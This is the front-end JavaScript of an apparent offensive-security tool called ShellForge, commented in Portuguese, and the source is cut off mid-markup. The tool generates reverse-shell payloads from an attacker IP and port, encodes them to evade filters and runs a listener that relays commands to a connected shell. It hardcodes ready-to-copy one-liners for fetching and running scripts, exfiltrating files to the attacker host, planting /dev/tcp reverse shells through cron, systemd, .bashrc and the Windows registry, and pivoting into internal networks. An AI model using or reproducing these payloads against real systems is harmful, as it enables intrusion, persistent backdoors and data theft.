// app.js — Preact + htm (sem build step)
// Globals: window.preact, window.preactHooks, window.htm, window.RevshellLib
(() => {
  'use strict';

  const { h, render } = window.preact;
  const { useState, useEffect, useRef, useCallback, useMemo } = window.preactHooks;
  const html = window.htm.bind(h);
  const lib = window.RevshellLib;

  // ── Utilitários ────────────────────────────────────────────────────

  function lsGet(key, fb) {
    try { const v = localStorage.getItem(key); return v !== null ? JSON.parse(v) : fb; }
    catch (_) { return fb; }
  }
  function lsSet(key, v) { try { localStorage.setItem(key, JSON.stringify(v)); } catch (_) {} }

  function useLS(key, init) {
    const [v, setV] = useState(() => lsGet(key, init));
    const set = useCallback(next => {
      setV(prev => {
        const val = typeof next === 'function' ? next(prev) : next;
        lsSet(key, val);
        return val;
      });
    }, [key]);
    return [v, set];
  }

  // Autenticação via cookie HttpOnly definido pelo servidor ao servir index.html.
  // O browser envia o cookie automaticamente em fetch (same-origin) e EventSource.
  // Não há token visível no DOM ou no JS — JS não consegue ler cookies HttpOnly.

  async function apiGet(path) {
    const r = await fetch(path);
    const j = await r.json();
    if (!r.ok) throw new Error(j.error || 'erro');
    return j;
  }

  async function apiPost(path, body) {
    const r = await fetch(path, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
    const j = await r.json();
    if (!r.ok) throw new Error(j.error || 'erro');
    return j;
  }

  // Remove sequências de escape ANSI do output de processos (nc, socat, etc.).
  function stripAnsi(str) {
    // eslint-disable-next-line no-control-regex
    return str
      .replace(/\x1b\[[0-9;]*[a-zA-Z]/g, '')    // CSI (ESC[) — cores, cursors
      .replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, '') // OSC (ESC]) — set title, hyperlinks
      .replace(/\x1bP[^\x1b]*\x1b\\/g, '')       // DCS (ESC P) — device control
      .replace(/\x1b_[^\x1b]*\x1b\\/g, '')       // APC (ESC _) — private
      .replace(/\x1b[()][A-Z0-9]/g, '');         // character set designation
  }

  async function copyClip(text) {
    try { await navigator.clipboard.writeText(text); }
    catch (_) {
      const ta = Object.assign(document.createElement('textarea'), { value: text });
      document.body.appendChild(ta); ta.select();
      document.execCommand('copy'); document.body.removeChild(ta);
    }
  }

  function triggerDl(name, blobContent, type) {
    const blob = new Blob([blobContent], { type: type || 'text/plain;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const a = Object.assign(document.createElement('a'), { href: url, download: name });
    document.body.appendChild(a); a.click(); document.body.removeChild(a);
    setTimeout(() => URL.revokeObjectURL(url), 2000);
  }

  // ── Notificação browser ────────────────────────────────────────────

  function requestNotifyPermission() {
    if ('Notification' in window && Notification.permission === 'default') {
      Notification.requestPermission().catch(() => {});
    }
  }

  function notifyShellConnected(port) {
    if (!('Notification' in window) || Notification.permission !== 'granted') return;
    try {
      new Notification('ShellForge — shell conectado!', {
        body: `Conexão recebida na porta ${port}`,
        icon: '/favicon.ico',
        tag: `sf-connect-${port}`
      });
    } catch (_) {}
  }

  // ── Toast (singleton) ──────────────────────────────────────────────

  let _toast = () => {};
  const toast = msg => _toast(msg);

  function Toast() {
    const [{ msg, vis }, setState] = useState({ msg: '', vis: false });
    const t = useRef(null);
    _toast = useCallback(m => {
      setState({ msg: m, vis: true });
      clearTimeout(t.current);
      t.current = setTimeout(() => setState(s => ({ ...s, vis: false })), 1600);
    }, []);
    return html`<div class=${'toast' + (vis ? ' show' : '')}>${msg}</div>`;
  }

  // Histórico de payloads copiados/baixados — persistido em localStorage (U5).
  let _historySetFn = () => {};
  function addToHistory(entry) {
    _historySetFn(prev => {
      const list = [entry, ...prev.filter(e => e.ts !== entry.ts)];
      const next = list.slice(0, 30);
      lsSet('shellforge.history', next);
      return next;
    });
  }

  async function copy(text, name) {
    await copyClip(text);
    toast('copiado para a area de transferencia');
    if (name) addToHistory({ name, cmd: text, ts: Date.now(), action: 'copy' });
  }
  function dl(name, content) {
    triggerDl(name, content);
    toast(`baixando ${name}`);
    addToHistory({ name, cmd: content, ts: Date.now(), action: 'download' });
  }

  // ── Chips ──────────────────────────────────────────────────────────

  const Chips = ({ values, active, onPick }) => html`
    <div class="chips">
      <span class=${'chip' + (active === null ? ' active' : '')} onClick=${() => onPick(null)}>todos</span>
      ${values.map(v => html`
        <span key=${v} class=${'chip' + (active === v ? ' active' : '')}
          data-value=${v} onClick=${() => onPick(v)}>${v}</span>`)}
    </div>`;

  // ── Indicador de conectividade ─────────────────────────────────────

  function useServerOnline() {
    const [online, setOnline] = useState(true);
    useEffect(() => {
      let alive = true;
      async function ping() {
        try {
          const r = await fetch('/api/ping');
          if (alive) setOnline(r.ok);
        } catch (_) { if (alive) setOnline(false); }
      }
      ping();
      const id = setInterval(ping, 5000);
      return () => { alive = false; clearInterval(id); };
    }, []);
    return online;
  }

  // ── TitleBar ───────────────────────────────────────────────────────

  const TitleBar = ({ theme, onChange }) => {
    const online = useServerOnline();
    return html`
      <div class="titlebar">
        <span class="dot red"></span><span class="dot yellow"></span><span class="dot green"></span>
        <span class="title">root@kali: ~/shellforge</span>
        <span class=${'server-badge ' + (online ? 'online' : 'offline')}
          title=${online ? 'servidor online' : 'servidor offline / sem resposta'}>
          ${online ? '● online' : '● offline'}
        </span>
        <select class="theme-select" title="Tema" value=${theme}
          onChange=${e => onChange(e.target.value)}>
          <option value="dark">terminal (escuro)</option>
          <option value="light">claro</option>
          <option value="contrast">alto contraste</option>
        </select>
      </div>`;
  };

  // ── ParamsPanel ────────────────────────────────────────────────────

  function ParamsPanel({ ip, port, shell, encoding, shells, setIp, setPort, setShell, setEncoding, targets, setTargets }) {
    const [tName, setTName] = useState('');
    const [tIdx, setTIdx] = useState('');
    const ipOk = lib.isValidIp(ip);
    const portOk = lib.isValidPort(port);

    async function detectIp() {
      try {
        const { ips } = await apiGet('/api/ips');
        if (ips && ips.length) { setIp(ips[0].address); toast(`IP: ${ips[0].address}`); }
        else toast('nenhum IP de rede encontrado');
      } catch (_) { toast('falha ao detectar IP'); }
    }

    function saveTarget() {
      const name = tName.trim();
      if (!name) { toast('informe um nome para o alvo'); return; }
      setTargets(prev => {
        const list = [...prev];
        const idx = list.findIndex(x => x.name === name);
        const t = { name, ip, port, shell };
        if (idx >= 0) list[idx] = t; else list.push(t);
        setTIdx(String(list.findIndex(x => x.name === name)));
        return list;
      });
      toast(`"${name}" salvo`);
    }

    function loadTarget(idx) {
      setTIdx(idx);
      if (!idx) return;
      const t = targets[+idx];
      if (!t) return;
      setIp(t.ip); setPort(t.port); if (t.shell) setShell(t.shell);
      setTName(t.name);
    }

    function delTarget() {
      if (!tIdx) return;
      const t = targets[+tIdx];
      setTargets(prev => { const l = [...prev]; l.splice(+tIdx, 1); return l; });
      setTIdx('');
      if (t) toast(`"${t.name}" removido`);
    }

    return html`
      <div class="panel">
        <h2>1. Parametros</h2>
        <div class="grid">
          <div>
            <label>IP (LHOST)</label>
            <input type="text" value=${ip} placeholder="10.10.10.10" autocomplete="off"
              class=${ipOk ? '' : 'invalid'} onInput=${e => setIp(e.target.value)} />
            <div class="field-error">${ipOk ? '' : 'IP/host invalido'}</div>
          </div>
          <div>
            <label>Porta (LPORT)</label>
            <input type="text" value=${port} placeholder="4444" autocomplete="off"
              class=${portOk ? '' : 'invalid'} onInput=${e => setPort(e.target.value)} />
            <div class="field-error">${portOk ? '' : 'porta deve ser 1-65535'}</div>
          </div>
          <div>
            <label>Shell</label>
            <select value=${shell} onChange=${e => setShell(e.target.value)}>
              ${shells.map(s => html`<option key=${s} value=${s}>${s}</option>`)}
            </select>
          </div>
          <div>
            <label>Codificar saida</label>
            <select value=${encoding} onChange=${e => setEncoding(e.target.value)}>
              <option value="none">nenhuma</option>
              <option value="base64">base64</option>
              <option value="base64url-ps">base64 (PowerShell -EncodedCommand)</option>
              <option value="url">URL-encode</option>
              <option value="double-url">Double URL-encode</option>
              <option value="hex">Hexadecimal</option>
              <option value="unicode">Unicode escape</option>
              <option value="xor">XOR 0x41</option>
            </select>
          </div>
        </div>
        <div class="grid u-params-extra">
          <div>
            <label> </label>
            <button class="copy-btn" onClick=${detectIp}>detectar IP local</button>
          </div>
          <div>
            <label>Salvar alvo como</label>
            <div class="u-input-row">
              <input type="text" value=${tName} placeholder="nome do alvo" autocomplete="off"
                onInput=${e => setTName(e.target.value)} />
              <button class="copy-btn" onClick=${saveTarget}>salvar</button>
            </div>
          </div>
          <div>
            <label>Alvos salvos</label>
            <div class="u-input-row">
              <select value=${tIdx} onChange=${e => loadTarget(e.target.value)}>
                <option value="">— nenhum —</option>
                ${targets.map((t, i) => html`
                  <option key=${t.name} value=${String(i)}>${t.name} (${t.ip}:${t.port})</option>`)}
              </select>
              <button class="copy-btn" title="Remover alvo" onClick=${delTarget}>x</button>
            </div>
          </div>
        </div>
      </div>`;
  }

  // ── FilterPanel ────────────────────────────────────────────────────

  function FilterPanel({ data, search, setSearch, activeOs, setOs, activeType, setType, onlyFavs, setFavs, count }) {
    const osTags = useMemo(() => {
      const s = new Set();
      data.reverseShellCommands.forEach(e => lib.osTagsOf(e.meta || []).forEach(t => s.add(t)));
      return [...s].sort();
    }, [data]);

    return html`
      <div class="panel">
        <h2>2. Filtrar payloads</h2>
        <div class="search-row">
          <input type="text" id="search-input" value=${search}
            placeholder="Buscar por nome ou comando (ex: nc, python, powershell) — tecla '/' foca aqui"
            onInput=${e => setSearch(e.target.value)} />
          <span class="count-pill">${count} payload(s)</span>
        </div>
        <div>
          <label>Sistema</label>
          <${Chips} values=${osTags} active=${activeOs} onPick=${setOs} />
        </div>
        <div>
          <label>Categoria</label>
          <${Chips} values=${lib.KNOWN_TYPES} active=${activeType} onPick=${setType} />
        </div>
        <div>
          <label> </label>
          <div class="chips">
            <span class=${'chip' + (onlyFavs ? ' active' : '')}
              onClick=${() => setFavs(!onlyFavs)}>★ somente favoritos</span>
          </div>
        </div>
      </div>`;
  }

  // ── PayloadRow ─────────────────────────────────────────────────────

  function PayloadRow({ entry, ip, port, shell, encoding, isFav, onFavToggle, listenerCommands, onGoListener }) {
    const filled = useMemo(() => {
      const raw = lib.fillPlaceholders(entry.command, { ip, port, shell });
      return encoding && encoding !== 'none' ? lib.encodePayload(raw, encoding) : raw;
    }, [entry.command, ip, port, shell, encoding]);

    const [copied, setCopied] = useState(false);
    const osTags = lib.osTagsOf(entry.meta || []);

    function doCopy() {
      copy(filled, entry.name); setCopied(true);
      setTimeout(() => setCopied(false), 1000);
    }

    function doDownload() {
      const ext = lib.guessExtension(entry, filled);
      dl(`${lib.slugify(entry.name)}.${ext}`, filled + '\n');
    }

    function goListener() {
      onGoListener(lib.suggestListenerIndex(entry, listenerCommands));
    }

    return html`
      <tr>
        <td>
          <span class=${'fav-star' + (isFav ? ' active' : '')} title="Favoritar"
            onClick=${onFavToggle}>${isFav ? '★' : '☆'}</span>
        </td>
        <td>
          <div>${entry.name}</div>
          <div class="u-mt4">
            ${osTags.map(t => html`<span key=${t} class="meta-tag">${t}</span>`)}
          </div>
        </td>
        <td class="cmd-cell" title="Clique para copiar" onClick=${() => copy(filled)}>${filled}</td>
        <td>
          <button class=${'copy-btn' + (copied ? ' copied' : '')} onClick=${doCopy}>
            ${copied ? 'ok' : 'copiar'}
          </button>
        </td>
        <td><button class="copy-btn" onClick=${doDownload}>baixar</button></td>
        <td>
          <button class="copy-btn" title="Ir para listener recomendado" onClick=${goListener}>
            listener
          </button>
        </td>
      </tr>`;
  }

  // ── ListenerPanel ──────────────────────────────────────────────────

  function ListenerPanel({ listenerCommands, ip, port, shell, selectedIdx, setSelectedIdx, panelRef }) {
    const [name, cmd] = listenerCommands[selectedIdx] || ['listener', ''];
    const filled = lib.fillPlaceholders(cmd, { ip, port, shell });

    return html`
      <div class="panel" id="listener-panel" ref=${panelRef}>
        <h2>4. Listener (no atacante)</h2>
        <div class="listener-row">
          <div class="u-listener-select">
            <label>Comando de listener</label>
            <select value=${selectedIdx} onChange=${e => setSelectedIdx(+e.target.value)}>
              ${listenerCommands.map(([n], i) => html`<option key=${i} value=${i}>${n}</option>`)}
            </select>
          </div>
        </div>
        <div class="table-wrap u-scroll-90">
          <table><tbody>
            <tr>
              <td class="cmd-cell u-w100p">${filled}</td>
              <td class="u-w60"><button class="copy-btn" onClick=${() => copy(filled)}>copiar</button></td>
              <td class="u-w60">
                <button class="copy-btn"
                  onClick=${() => dl(`${lib.slugify(name)}-listener.sh`, filled + '\n')}>
                  baixar
                </button>
              </td>
            </tr>
          </tbody></table>
        </div>
        <div class="hint">Execute este comando manualmente na sua maquina atacante antes de disparar o payload.</div>
      </div>`;
  }

  // ── ShellUpgradePanel ─────────────────────────────────────────────

  const UPGRADE_STEPS = [
    {
      label: 'python3 pty',
      cmd: "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
      hint: 'Spawna bash com pty via Python 3'
    },
    {
      label: 'python2 pty',
      cmd: "python -c 'import pty; pty.spawn(\"/bin/bash\")'",
      hint: 'Idem com Python 2'
    },
    {
      label: 'script /dev/null',
      cmd: 'script /dev/null -c bash',
      hint: 'Alternativa sem Python — usa script(1)'
    },
    {
      label: 'socat pty',
      cmd: 'socat exec:\'bash -li\',pty,stderr,setsid,sigint,sane tcp:{LHOST}:{LPORT}',
      hint: 'Reverse shell com pty completo via socat (preencha LHOST/LPORT)'
    },
    {
      label: 'stty raw + fg',
      cmd: '# No terminal LOCAL (atacante):\nCtrl+Z\nstty raw -echo; fg\nreset\nexport TERM=xterm SHELL=bash',
      hint: 'Após obter pty: suspende nc, ajusta stty local e retoma'
    },
    {
      label: 'fix COLUMNS/ROWS',
      cmd: 'stty rows 50 columns 220',
      hint: 'Ajusta dimensões do terminal após upgrade (use: stty size no local)'
    },
    {
      label: 'buscar SUID',
      cmd: 'find / -perm -4000 -type f 2>/dev/null',
      hint: 'Lista binários SUID para privesc'
    },
    {
      label: 'buscar writable',
      cmd: 'find / -writable -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null',
      hint: 'Arquivos graváveis no sistema'
    },
    {
      label: 'LinPEAS (curl)',
      cmd: 'curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh',
      hint: 'Baixa e executa LinPEAS para enumeração automática'
    },
    {
      label: 'whoami + id',
      cmd: 'whoami && id && hostname && uname -a',
      hint: 'Informações rápidas sobre o usuário e sistema'
    }
  ];

  function ShellUpgradePanel() {
    const [copied, setCopied] = useState(null);

    function doCopy(idx, cmd) {
      copy(cmd, UPGRADE_STEPS[idx].label);
      setCopied(idx);
      setTimeout(() => setCopied(c => c === idx ? null : c), 1000);
    }

    return html`
      <div class="panel">
        <h2>5. Upgrade de shell & pós-exploração</h2>
        <div class="hint u-mb10">
          One-liners prontos para transformar uma shell dumb em pty interativo e iniciar enumeração.
        </div>
        <div class="table-wrap">
          <table>
            <thead><tr>
              <th class="u-w120">Ação</th>
              <th>Comando</th>
              <th class="u-w56"></th>
            </tr></thead>
            <tbody>
              ${UPGRADE_STEPS.map((s, i) => html`
                <tr key=${i}>
                  <td class="u-fs-sm"><strong>${s.label}</strong><br/>
                    <span class="u-opacity-7 u-fs-xs">${s.hint}</span></td>
                  <td class="cmd-cell" title="Clique para copiar" onClick=${() => doCopy(i, s.cmd)}>${s.cmd}</td>
                  <td><button class=${'copy-btn' + (copied === i ? ' copied' : '')}
                    onClick=${() => doCopy(i, s.cmd)}>${copied === i ? 'ok' : 'copiar'}</button></td>
                </tr>`)}
            </tbody>
          </table>
        </div>
      </div>`;
  }

  // ── FileTransferPanel ──────────────────────────────────────────────

  const FILE_TRANSFER_CMDS = [
    { label: 'Python3 HTTP Server', cmd: 'python3 -m http.server 8080', hint: 'Inicia servidor HTTP no diretorio atual (atacante)' },
    { label: 'wget', cmd: 'wget http://{LHOST}:8080/file -O /tmp/file', hint: 'Baixa arquivo do atacante (alvo Linux)' },
    { label: 'curl', cmd: 'curl http://{LHOST}:8080/file -o /tmp/file', hint: 'Baixa arquivo do atacante (alvo Linux)' },
    { label: 'certutil', cmd: 'certutil -urlcache -split -f http://{LHOST}:8080/file %TEMP%\\\\file', hint: 'Baixa arquivo (alvo Windows, LOLBin)' },
    { label: 'bitsadmin', cmd: 'bitsadmin /transfer j http://{LHOST}:8080/file %TEMP%\\\\file', hint: 'Download via BITS (alvo Windows)' },
    { label: 'PowerShell Download', cmd: "powershell -c \"(New-Object Net.WebClient).DownloadFile('http://{LHOST}:8080/file','C:\\\\Temp\\\\file')\"", hint: 'Download via PowerShell (alvo Windows)' },
    { label: 'PowerShell IWR', cmd: 'Invoke-WebRequest -Uri http://{LHOST}:8080/file -OutFile C:\\\\Temp\\\\file', hint: 'Download com IWR (PowerShell 3+)' },
    { label: 'nc receber', cmd: 'nc -lvnp 4444 > file', hint: 'Recebe arquivo via nc (recebedor)' },
    { label: 'nc enviar', cmd: 'nc {LHOST} 4444 < file', hint: 'Envia arquivo via nc (remetente)' },
    { label: 'scp para alvo', cmd: 'scp file user@{LHOST}:/tmp/', hint: 'Copia via SSH para o alvo' },
    { label: 'base64 encode', cmd: 'base64 -w0 file', hint: 'Codifica arquivo em base64 (copiar/colar)' },
    { label: 'base64 decode', cmd: 'echo {BASE64} | base64 -d > file', hint: 'Decodifica base64 para arquivo' },
    { label: 'PHP Download', cmd: "php -r \"file_put_contents('file',file_get_contents('http://{LHOST}:8080/file'));\"", hint: 'Download via PHP (quando disponivel)' },
    { label: 'SMB (impacket)', cmd: 'impacket-smbserver share . -smb2support', hint: 'Servidor SMB (atacante, compartilha dir atual)' },
    { label: 'SMB copy', cmd: 'copy \\\\\\\\{LHOST}\\\\share\\\\file C:\\\\Temp\\\\file', hint: 'Copia do share SMB (alvo Windows)' },
  ];

  function FileTransferPanel() {
    const [copied, setCopied] = useState(null);
    function doCopy(idx, cmd) {
      copy(cmd, FILE_TRANSFER_CMDS[idx].label);
      setCopied(idx);
      setTimeout(() => setCopied(c => c === idx ? null : c), 1000);
    }
    return html`
      <div class="panel">
        <h2>6. Transferencia de arquivos</h2>
        <div class="hint u-mb10">One-liners para upload/download de ferramentas e exfiltracao de dados.</div>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Tecnica</th><th>Comando</th><th></th></tr></thead>
            <tbody>
              ${FILE_TRANSFER_CMDS.map((s, i) => html`
                <tr key=${i}>
                  <td class="u-fs-sm"><strong>${s.label}</strong><br/>
                    <span class="u-opacity-7 u-fs-xs">${s.hint}</span></td>
                  <td class="cmd-cell" title="Clique para copiar" onClick=${() => doCopy(i, s.cmd)}>${s.cmd}</td>
                  <td><button class=${'copy-btn' + (copied === i ? ' copied' : '')}
                    onClick=${() => doCopy(i, s.cmd)}>${copied === i ? 'ok' : 'copiar'}</button></td>
                </tr>`)}
            </tbody>
          </table>
        </div>
      </div>`;
  }

  // ── PersistencePanel ──────────────────────────────────────────────

  const PERSISTENCE_CMDS = [
    { label: 'Crontab', cmd: '(crontab -l 2>/dev/null; echo "* * * * * /bin/bash -c \'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\'") | crontab -', hint: 'Cron job que reconecta a cada minuto', os: 'linux' },
    { label: 'Systemd Service', cmd: 'echo "[Unit]\\nDescription=svc\\n[Service]\\nExecStart=/bin/bash -c \\"bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\\"\\nRestart=always\\n[Install]\\nWantedBy=multi-user.target" > /etc/systemd/system/svc.service && systemctl enable --now svc', hint: 'Servico systemd persistente (requer root)', os: 'linux' },
    { label: '.bashrc', cmd: 'echo "nohup bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1 &" >> ~/.bashrc', hint: 'Executa shell reverso ao abrir terminal', os: 'linux' },
    { label: 'at job', cmd: 'echo "/bin/bash -c \'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\'" | at now + 1 minute', hint: 'Agenda execucao com at(1)', os: 'linux' },
    { label: 'SSH authorized_keys', cmd: 'echo "ssh-rsa AAAA..." >> ~/.ssh/authorized_keys', hint: 'Adiciona chave SSH do atacante', os: 'linux' },
    { label: 'Registry Run Key', cmd: 'reg add HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run /v svc /t REG_SZ /d "C:\\\\Temp\\\\shell.exe"', hint: 'Executa ao login do usuario', os: 'windows' },
    { label: 'Scheduled Task', cmd: 'schtasks /create /tn svc /tr "C:\\\\Temp\\\\shell.exe" /sc minute /mo 1', hint: 'Task agendada a cada minuto', os: 'windows' },
    { label: 'Startup Folder', cmd: 'copy shell.exe "%APPDATA%\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\\\\svc.exe"', hint: 'Copia para pasta de inicializacao', os: 'windows' },
    { label: 'DLL Hijacking', cmd: '# Encontrar DLL faltante: procmon > filter: NAME NOT FOUND + .dll\\n# Compilar DLL maliciosa e colocar no path do executavel', hint: 'Tecnica de DLL hijacking (conceitual)', os: 'windows' },
    { label: 'udev rule', cmd: 'echo \'ACTION=="add",RUN+="/tmp/shell.sh"\' > /etc/udev/rules.d/71-shell.rules', hint: 'Executa ao conectar dispositivo USB', os: 'linux' },
  ];

  function PersistencePanel() {
    const [copied, setCopied] = useState(null);
    const [osFilter, setOsFilter] = useState(null);
    function doCopy(idx, cmd) {
      copy(cmd, PERSISTENCE_CMDS[idx].label);
      setCopied(idx);
      setTimeout(() => setCopied(c => c === idx ? null : c), 1000);
    }
    const items = PERSISTENCE_CMDS.filter(s => !osFilter || s.os === osFilter);
    return html`
      <div class="panel">
        <h2>7. Persistencia</h2>
        <div class="hint u-mb10">Tecnicas para manter acesso apos reboot. Adapte os placeholders ao seu cenario.</div>
        <div class="chips u-mb10">
          <span class=${'chip' + (osFilter === null ? ' active' : '')} onClick=${() => setOsFilter(null)}>todos</span>
          <span class=${'chip' + (osFilter === 'linux' ? ' active' : '')} onClick=${() => setOsFilter('linux')}>linux</span>
          <span class=${'chip' + (osFilter === 'windows' ? ' active' : '')} onClick=${() => setOsFilter('windows')}>windows</span>
        </div>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Tecnica</th><th>Comando</th><th></th></tr></thead>
            <tbody>
              ${items.map((s) => { const idx = PERSISTENCE_CMDS.indexOf(s); return html`
                <tr key=${s.label}>
                  <td class="u-fs-sm"><strong>${s.label}</strong> <span class="meta-tag">${s.os}</span><br/>
                    <span class="u-opacity-7 u-fs-xs">${s.hint}</span></td>
                  <td class="cmd-cell" title="Clique para copiar" onClick=${() => doCopy(idx, s.cmd)}>${s.cmd}</td>
                  <td><button class=${'copy-btn' + (copied === idx ? ' copied' : '')}
                    onClick=${() => doCopy(idx, s.cmd)}>${copied === idx ? 'ok' : 'copiar'}</button></td>
                </tr>`; })}
            </tbody>
          </table>
        </div>
      </div>`;
  }

  // ── PivotingPanel ─────────────────────────────────────────────────

  const PIVOTING_CMDS = [
    { label: 'SSH Local Forward', cmd: 'ssh -L {LPORT}:{TARGET}:{RPORT} user@jumphost', hint: 'Encaminha porta local para alvo via jump host' },
    { label: 'SSH Remote Forward', cmd: 'ssh -R {RPORT}:localhost:{LPORT} user@jumphost', hint: 'Expoe porta local no servidor remoto' },
    { label: 'SSH Dynamic (SOCKS)', cmd: 'ssh -D 1080 user@jumphost', hint: 'Proxy SOCKS via SSH (use com proxychains)' },
    { label: 'Chisel Server', cmd: 'chisel server --reverse --port {LPORT}', hint: 'Servidor chisel no atacante' },
    { label: 'Chisel Client (SOCKS)', cmd: 'chisel client {LHOST}:{LPORT} R:socks', hint: 'Cliente chisel no alvo — SOCKS reverso' },
    { label: 'Chisel Port Forward', cmd: 'chisel client {LHOST}:{LPORT} R:{RPORT}:{TARGET}:{TPORT}', hint: 'Forward de porta especifica via chisel' },
    { label: 'Ligolo-ng Proxy', cmd: 'ligolo-proxy -selfcert -laddr 0.0.0.0:{LPORT}', hint: 'Proxy ligolo no atacante' },
    { label: 'Ligolo-ng Agent', cmd: 'ligolo-agent -connect {LHOST}:{LPORT} -ignore-cert', hint: 'Agent ligolo no alvo pivoteado' },
    { label: 'socat Port Forward', cmd: 'socat TCP-LISTEN:{LPORT},fork TCP:{TARGET}:{RPORT}', hint: 'Forward simples com socat' },
    { label: 'Proxychains', cmd: 'proxychains4 -q nmap -sT -Pn {TARGET}', hint: 'Roda comando via proxy SOCKS (edite /etc/proxychains4.conf)' },
    { label: 'sshuttle', cmd: 'sshuttle -r user@jumphost {SUBNET}/24', hint: 'VPN sobre SSH para sub-rede inteira' },
    { label: 'Metasploit autoroute', cmd: 'run autoroute -s {SUBNET}/24', hint: 'Rota via sessao meterpreter (dentro do msf)' },
    { label: 'Metasploit SOCKS', cmd: 'use auxiliary/server/socks_proxy; set SRVPORT 1080; run', hint: 'Proxy SOCKS via Metasploit' },
    { label: 'Netsh portproxy', cmd: 'netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport={LPORT} connectaddress={TARGET} connectport={RPORT}', hint: 'Port forwarding nativo do Windows' },
    { label: 'plink (PuTTY)', cmd: 'plink.exe -ssh -l user -pw pass -R {RPORT}:127.0.0.1:{LPORT} {LHOST}', hint: 'Reverse tunnel via PuTTY (Windows)' },
  ];

  function PivotingPanel() {
    const [copied, setCopied] = useState(null);
    function doCopy(idx, cmd) {
      copy(cmd, PIVOTING_CMDS[idx].label);
      setCopied(idx);
      setTimeout(() => setCopied(c => c === idx ? null : c), 1000);
    }
    return html`
      <div class="panel">
        <h2>8. Pivoting & Port Forwarding</h2>
        <div class="hint u-mb10">Tecnicas para encaminhar trafego e acessar redes internas via host comprometido.</div>
        <div class="table-wrap">
          <table>
            <thead><tr><th>Tecnica</th><th>Comando</th><th></th></tr></thead>
            <tbody>
              ${PIVOTING_CMDS.map((s, i) => html`
                <tr key=${i}>
                  <td class="u-fs-sm"><strong>${s.label}</strong><br/>
                    <span class="u-opacity-7 u-fs-xs">${s.hint}</span></td>
                  <td class="cmd-cell" title="Clique para copiar" onClick=${() => doCopy(i, s.cmd)}>${s.cmd}</td>
                  <td><button class=${'copy-btn' + (copied === i ? ' copied' : '')}
                    onClick=${() => doCopy(i, s.cmd)}>${copied === i ? 'ok' : 'copiar'}</button></td>
                </tr>`)}
            </tbody>
          </table>
        </div>
      </div>`;
  }

  // ── AutoListenerPanel ──────────────────────────────────────────────

  function AutoListenerPanel({ defaultPort }) {
    const [ltype, setLtype] = useState('nc');
    const [lport, setLport] = useState(defaultPort);
    const [running, setRunning] = useState(false);
    const [output, setOutput] = useState('');
    const [status, setStatus] = useState('');
    const [notifyEnabled, setNotifyEnabled] = useState(false);
    const [cmdInput, setCmdInput] = useState('');
    const [stdinAvail, setStdinAvail] = useState(false);
    const sseRef = useRef(null);
    const outRef = useRef(null);
    const prevLinesRef = useRef(0);

    useEffect(() => { if (!running) setLport(defaultPort); }, [defaultPort]);

    // Detecta nova linha de output que indica shell conectado (U4).
    function checkForConnection(newLine) {
      if (!notifyEnabled) return;
      const low = newLine.toLowerCase();
      if (low.includes('connect') || low.includes('open') || low.includes('bash') || low.includes('sh:')) {
        notifyShellConnected(lport);
      }
    }

    function appendLine(line) {
      setOutput(o => o + line);
      checkForConnection(line);
      setTimeout(() => { if (outRef.current) outRef.current.scrollTop = outRef.current.scrollHeight; }, 10);
    }

    async function requestNotify() {
      await requestNotifyPermission();
      setNotifyEnabled('Notification' in window && Notification.permission === 'granted');
      toast(Notification.permission === 'granted' ? 'notificações ativadas' : 'permissão negada');
    }

    async function start() {
      const p = parseInt(lport, 10);
      if (!p || p < 1 || p > 65535) { toast('porta inválida'); return; }
      setOutput(''); setStatus('iniciando...'); prevLinesRef.current = 0; setStdinAvail(false);
      try {
        const r = await apiPost('/api/listener/start', { port: p, type: ltype });
        setRunning(true);
        setStatus(`✔ listener ativo na porta ${r.port} (pid ${r.pid}) — aguardando conexão...`);
        if (sseRef.current) sseRef.current.close();
        const sse = new EventSource(`/api/listener/events/${p}`);
        sseRef.current = sse;
        sse.addEventListener('data', ev => {
          try {
            const line = stripAnsi(JSON.parse(ev.data).line);
            appendLine(line);
            // stdin disponível se recebemos qualquer output (shell conectou)
            setStdinAvail(true);
          } catch (_) {}
        });
        const done = () => {
          setRunning(false); setStdinAvail(false);
          setStatus('■ listener encerrado'); sse.close(); sseRef.current = null;
        };
        sse.addEventListener('close', done);
        sse.addEventListener('error', done);
      } catch (e) { setStatus(`✗ ${e.message}`); }
    }

    async function stop() {
      const p = parseInt(lport, 10);
      try { await apiPost('/api/listener/stop', { port: p }); } catch (_) {}
      setRunning(false); setStdinAvail(false); setStatus('■ listener encerrado');
      if (sseRef.current) { sseRef.current.close(); sseRef.current = null; }
    }

    async function sendStdin() {
      if (!cmdInput || !running) return;
      const p = parseInt(lport, 10);
      const data = cmdInput + '\n';
      setCmdInput('');
      try {
        await apiPost('/api/listener/write', { port: p, data });
      } catch (e) {
        toast(`stdin: ${e.message}`);
      }
    }

    return html`
      <div class="panel">
        <h2>6. Listener automático</h2>
        <div class="hint u-mb10">
          Inicia nc/ncat/socat/pwncat localmente via servidor HTTP (apenas 127.0.0.1).
          Quando uma shell conectar, o campo abaixo do output permite enviar comandos diretamente.
        </div>
        <div class="grid u-mb10">
          <div>
            <label>Ferramenta</label>
            <select value=${ltype} onChange=${e => setLtype(e.target.value)}>
              <option value="nc">nc (netcat)</option>
              <option value="ncat">ncat</option>
              <option value="rlwrap">rlwrap + nc</option>
              <option value="socat">socat (pty)</option>
              <option value="pwncat">pwncat-cs</option>
            </select>
          </div>
          <div>
            <label>Porta</label>
            <input type="text" value=${lport} autocomplete="off" class="u-w100"
              onInput=${e => setLport(e.target.value)} />
          </div>
          <div class="u-flex-ae u-gap6">
            <button class="copy-btn" onClick=${start} disabled=${running}>▶ iniciar</button>
            <button class="copy-btn" onClick=${stop} disabled=${!running}>■ parar</button>
